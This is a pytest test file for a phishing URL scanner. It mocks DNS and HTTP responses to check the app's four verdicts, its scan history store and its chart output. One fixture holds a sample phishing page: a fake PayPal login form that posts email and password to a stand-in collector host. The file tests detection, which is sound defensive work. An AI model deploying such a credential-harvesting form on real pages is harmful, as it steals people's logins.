"""Automated offline tests covering all 4 scan outcomes:
Legitimate, Phishing, Unable to Assess, and Website Not Found (DNS NXDOMAIN)."""

from __future__ import annotations

import builtins
from pathlib import Path
from unittest.mock import MagicMock

import dns.exception
import dns.resolver
import pytest
from requests.exceptions import ConnectionError as ReqConnectionError, SSLError, Timeout
import streamlit as st

import app as psx_app
from src.config import MODEL_V3_PATH
from src.feature_extractor import _verify_domain_dns, extract_live_features
from src.history_store import HistoryStore
from src.model_loader import load_model_bundle
from src.risk_assessment import (
    assess_website_not_found,
    build_incomplete_guidance,
    build_not_found_guidance,
    evaluate_scan_readiness,
)
from src.ui_components import build_history_chart, render_not_found_guidance_card


@pytest.fixture(scope="module")
def v3_bundle():
    return load_model_bundle(MODEL_V3_PATH)


def _mock_resolver(monkeypatch, side_effect_fn):
    fake_resolver = MagicMock()
    fake_resolver.resolve.side_effect = side_effect_fn
    monkeypatch.setattr(dns.resolver, "Resolver", lambda configure=True: fake_resolver)
    return fake_resolver


def test_nxdomain_returns_website_not_found(tmp_path: Path, monkeypatch, v3_bundle):
    def raise_nxdomain(host, rdtype, lifetime=None):
        raise dns.resolver.NXDOMAIN()

    _mock_resolver(monkeypatch, raise_nxdomain)
    store = HistoryStore(tmp_path / "four_outcomes.db")

    ext, ar, contribs, base_logit = psx_app.run_scan(
        "https://this-domain-does-not-exist-test.invalid",
        v3_bundle,
        store,
        fetch_live=True,
    )
    assert ext.fetch_status == "nxdomain"
    assert "NXDOMAIN" in (ext.error_message or "")
    assert ar.verdict == "Website Not Found"
    assert ar.predicted_class is None
    assert ar.risk_score is None
    assert ar.phishing_probability is None
    assert ar.legitimate_probability is None
    assert ar.model_confidence is None
    assert ar.risk_level == "Not Found"
    assert ar.is_assessable is False
    assert contribs is None
    assert base_logit is None

    rows = store.get_scans(verdict_filter="Website Not Found")
    assert len(rows) == 1
    assert rows[0]["risk_score"] is None
    assert rows[0]["fetch_status"] == "nxdomain"


def test_no_answer_aaaa_fallback_succeeds_or_stays_unable_to_assess(monkeypatch):
    # A returns NoAnswer, AAAA succeeds -> ("ok", None)
    def aaaa_ok(host, rdtype, lifetime=None):
        if rdtype == "A":
            raise dns.resolver.NoAnswer()
        return MagicMock()

    _mock_resolver(monkeypatch, aaaa_ok)
    assert _verify_domain_dns("ipv6-only.example") == ("ok", None)

    # Both A and AAAA return NoAnswer -> ("dns_no_answer", msg), NOT nxdomain
    def both_no_answer(host, rdtype, lifetime=None):
        raise dns.resolver.NoAnswer()

    _mock_resolver(monkeypatch, both_no_answer)
    status, msg = _verify_domain_dns("no-records.example")
    assert status == "dns_no_answer"
    assert "no A or AAAA" in (msg or "")

    # A returns NoAnswer, AAAA returns NXDOMAIN -> ("nxdomain", msg)
    def aaaa_nxdomain(host, rdtype, lifetime=None):
        if rdtype == "A":
            raise dns.resolver.NoAnswer()
        raise dns.resolver.NXDOMAIN()

    _mock_resolver(monkeypatch, aaaa_nxdomain)
    status2, msg2 = _verify_domain_dns("cname-dead.example")
    assert status2 == "nxdomain"
    assert "NXDOMAIN" in (msg2 or "")


@pytest.mark.parametrize(
    "dns_exc, expected_status",
    [
        (dns.resolver.LifetimeTimeout(), "timeout"),
        (dns.exception.Timeout(), "timeout"),
        (dns.resolver.NoNameservers(), "connection_error"),
        (dns.exception.DNSException("SERVFAIL"), "connection_error"),
    ],
)
def test_non_nxdomain_dns_errors_never_become_website_not_found(tmp_path: Path, monkeypatch, v3_bundle, dns_exc, expected_status):
    def raise_err(host, rdtype, lifetime=None):
        raise dns_exc

    _mock_resolver(monkeypatch, raise_err)
    store = HistoryStore(tmp_path / f"dns_{expected_status}.db")
    ext, ar, _, _ = psx_app.run_scan("https://transient-dns.example", v3_bundle, store, fetch_live=True)
    assert ext.fetch_status == expected_status
    assert ar.verdict == "Unable to Assess"
    assert ar.verdict != "Website Not Found"
    assert ar.risk_score is None


def test_missing_dnspython_falls_back_gracefully_without_guessing_nxdomain(monkeypatch):
    real_import = builtins.__import__

    def blocked_dns_import(name, globals=None, locals=None, fromlist=(), level=0):
        if name == "dns" or name.startswith("dns."):
            raise ImportError("simulated missing dnspython")
        return real_import(name, globals, locals, fromlist, level)

    monkeypatch.setattr(builtins, "__import__", blocked_dns_import)
    assert _verify_domain_dns("nonexistent-no-dnspython.invalid") == ("skip", None)


@pytest.mark.parametrize("http_code", [403, 404, 500])
def test_http_errors_and_network_errors_stay_unable_to_assess(monkeypatch, v3_bundle, http_code):
    _mock_resolver(monkeypatch, lambda host, rdtype, lifetime=None: MagicMock())
    mock_resp = MagicMock()
    mock_resp.status_code = http_code
    mock_resp.url = "https://http-err.example"
    mock_resp.headers = {"Content-Type": "text/html"}
    mock_resp.history = []

    monkeypatch.setattr("requests.Session.get", lambda self, *a, **kw: mock_resp)
    ext = extract_live_features("https://http-err.example", v3_bundle.features, fetch_live=True)
    assert ext.fetch_status == "http_error"
    assert ext.http_status == http_code
    ok, _, _, reason = evaluate_scan_readiness(ext.features, v3_bundle.features, fetch_status=ext.fetch_status)
    assert ok is False
    assert reason is not None


@pytest.mark.parametrize(
    "exc, expected_status",
    [
        (SSLError("hostname mismatch"), "ssl_error"),
        (Timeout("read timed out"), "timeout"),
        (ReqConnectionError("Errno 11001 getaddrinfo failed"), "connection_error"),
    ],
)
def test_ssl_timeout_connection_errors_never_website_not_found(monkeypatch, v3_bundle, exc, expected_status):
    _mock_resolver(monkeypatch, lambda host, rdtype, lifetime=None: MagicMock())

    def raise_http_exc(self, *a, **kw):
        raise exc

    monkeypatch.setattr("requests.Session.get", raise_http_exc)
    ext = extract_live_features("https://network-err.example", v3_bundle.features, fetch_live=True)
    assert ext.fetch_status == expected_status
    assert ext.fetch_status != "nxdomain"


def test_not_found_guidance_neutral_brand_note_and_html_safety(v3_bundle):
    feats = {f: None for f in v3_bundle.features}
    feats["DomainBrandTyposquatScore"] = 90.0
    g = build_not_found_guidance(
        reason="DNS returned NXDOMAIN (RCODE 3).",
        error_message="DNS returned NXDOMAIN (RCODE 3): domain 'www.instagrm-fake.invalid' does not exist.",
        features=feats,
    )
    assert "does NOT mean" in g["safety_warning"]
    assert g["brand_note"] is not None
    assert "DomainBrandTyposquatScore = 90" in g["brand_note"]
    assert "NOT classified as Phishing or Legitimate" in g["brand_note"]

    # Without typosquat signal, brand_note is omitted
    g_clean = build_not_found_guidance(reason="NXDOMAIN", features={"DomainBrandTyposquatScore": 0.0})
    assert g_clean["brand_note"] is None

    # DNS NoAnswer guidance remains Unable to Assess
    g_na = build_incomplete_guidance(fetch_status="dns_no_answer", reason="No A/AAAA")
    assert "no A or AAAA" in g_na["action_tip"]

    captured = []
    orig_md = st.markdown
    st.markdown = lambda body, **kw: captured.append((body, kw))
    try:
        render_not_found_guidance_card(g, "nxdomain")
    finally:
        st.markdown = orig_md

    assert len(captured) == 1
    body, kw = captured[0]
    assert kw.get("unsafe_allow_html") is True
    assert "NXDOMAIN (RCODE 3)" in body
    assert "DomainBrandTyposquatScore = 90" in body
    for line in body.splitlines():
        assert line.strip() != ""
        assert line == line.lstrip()


def test_all_four_outcomes_in_v3_pipeline_history_and_chart(tmp_path: Path, monkeypatch, v3_bundle):
    _mock_resolver(monkeypatch, lambda host, rdtype, lifetime=None: MagicMock())

    legit_html = (
        "<!doctype html><html><head>"
        "<title>AcmeDocs — Official Documentation</title>"
        "<meta name='description' content='Official AcmeDocs API reference and guides.'>"
        "<meta name='viewport' content='width=device-width, initial-scale=1'>"
        "<link rel='icon' href='/favicon.ico'>"
        "<link rel='stylesheet' href='/assets/app.css'>"
        "<script src='/assets/app.js'></script>"
        "</head><body>"
        "<img src='/assets/logo.png' alt='AcmeDocs'>"
        "<a href='/docs'>Docs</a><a href='/guides'>Guides</a><a href='/about'>About</a>"
        "<a href='https://github.com/acmedocs'>GitHub</a>"
        "<a href='https://twitter.com/acmedocs'>Twitter</a>"
        "<footer>&copy; 2026 AcmeDocs Inc. All rights reserved.</footer>"
        "</body></html>"
    )
    phish_html = (
        "<!doctype html><html><head><title>PayPal Security Account Verify Login</title></head>"
        "<body>"
        "<form action='https://evil-stealer.xyz/collect.php' method='post'>"
        "<input type='hidden' name='session' value='123'>"
        "<input type='text' name='email' placeholder='Email'>"
        "<input type='password' name='password' placeholder='Password'>"
        "<input type='submit' value='Verify Account'>"
        "</form>"
        "<a href='#'>Help</a><a href='javascript:void(0)'>Unlock</a>"
        "<p>Urgent: verify your bank credit card and PayPal wallet password immediately.</p>"
        "</body></html>"
    )

    def make_resp(url: str, html_body: str, status: int = 200):
        resp = MagicMock()
        resp.status_code = status
        resp.url = url
        resp.headers = {"Content-Type": "text/html; charset=utf-8"}
        resp.history = []
        resp.encoding = "utf-8"
        resp.apparent_encoding = "utf-8"
        resp.iter_content.return_value = [html_body.encode("utf-8")]
        resp.close.return_value = None
        return resp

    store = HistoryStore(tmp_path / "all_four.db")

    # 1. Legitimate
    monkeypatch.setattr("requests.Session.get", lambda self, url, *a, **kw: (
        make_resp(url, "", 404) if str(url).endswith("/robots.txt")
        else make_resp("https://www.acmedocs.org", legit_html, 200)
    ))
    _, ar_legit, _, _ = psx_app.run_scan("https://www.acmedocs.org", v3_bundle, store, fetch_live=True)
    assert ar_legit.verdict == "Legitimate"
    assert ar_legit.risk_score is not None and ar_legit.risk_score < 50.0

    # 2. Phishing
    monkeypatch.setattr("requests.Session.get", lambda self, url, *a, **kw: (
        make_resp(url, "", 404) if str(url).endswith("/robots.txt")
        else make_resp("http://paypal-verify-login.xyz/wp-content/uploads/login.php?next=https://evil.top", phish_html, 200)
    ))
    _, ar_phish, _, _ = psx_app.run_scan(
        "http://paypal-verify-login.xyz/wp-content/uploads/login.php?next=https://evil.top",
        v3_bundle,
        store,
        fetch_live=True,
    )
    assert ar_phish.verdict == "Phishing"
    assert ar_phish.risk_score is not None and ar_phish.risk_score >= 50.0

    # 3. Unable to Assess (reserved IP)
    _, ar_unable, _, _ = psx_app.run_scan("http://192.0.2.10/login", v3_bundle, store, fetch_live=True)
    assert ar_unable.verdict == "Unable to Assess"
    assert ar_unable.risk_score is None

    # 4. Website Not Found (NXDOMAIN)
    _mock_resolver(monkeypatch, lambda host, rdtype, lifetime=None: (_ for _ in ()).throw(dns.resolver.NXDOMAIN()))
    _, ar_nf, _, _ = psx_app.run_scan("https://nonexistent-domain-xyz.invalid", v3_bundle, store, fetch_live=True)
    assert ar_nf.verdict == "Website Not Found"
    assert ar_nf.risk_score is None

    # Verify KPI separation
    stats = store.get_summary_stats(model_version="v3")
    assert stats["total"] == 4
    assert stats["assessed_total"] == 2
    assert stats["legitimate"] == 1
    assert stats["phishing"] == 1
    assert stats["unable_to_assess"] == 1
    assert stats["website_not_found"] == 1
    expected_avg = round((ar_legit.risk_score + ar_phish.risk_score) / 2.0, 1)
    assert stats["avg_risk"] == expected_avg

    # Verify verdict filter & CSV export
    assert len(store.get_scans(verdict_filter="Website Not Found")) == 1
    assert len(store.get_scans(verdict_filter="Unable to Assess")) == 1
    assert len(store.get_scans(verdict_filter="Legitimate")) == 1
    assert len(store.get_scans(verdict_filter="Phishing")) == 1

    df = store.export_dataframe(model_version_filter="v3")
    assert set(df["verdict"]) == {"Legitimate", "Phishing", "Unable to Assess", "Website Not Found"}

    # Verify 3-series chart
    fig = build_history_chart(store.get_scans(model_version_filter="v3"), version_label="Model V3 Only")
    trace_names = [t.name for t in fig.data]
    assert "Assessed Scans" in trace_names
    assert "Unable to Assess (N/A)" in trace_names
    assert "Website Not Found (N/A)" in trace_names
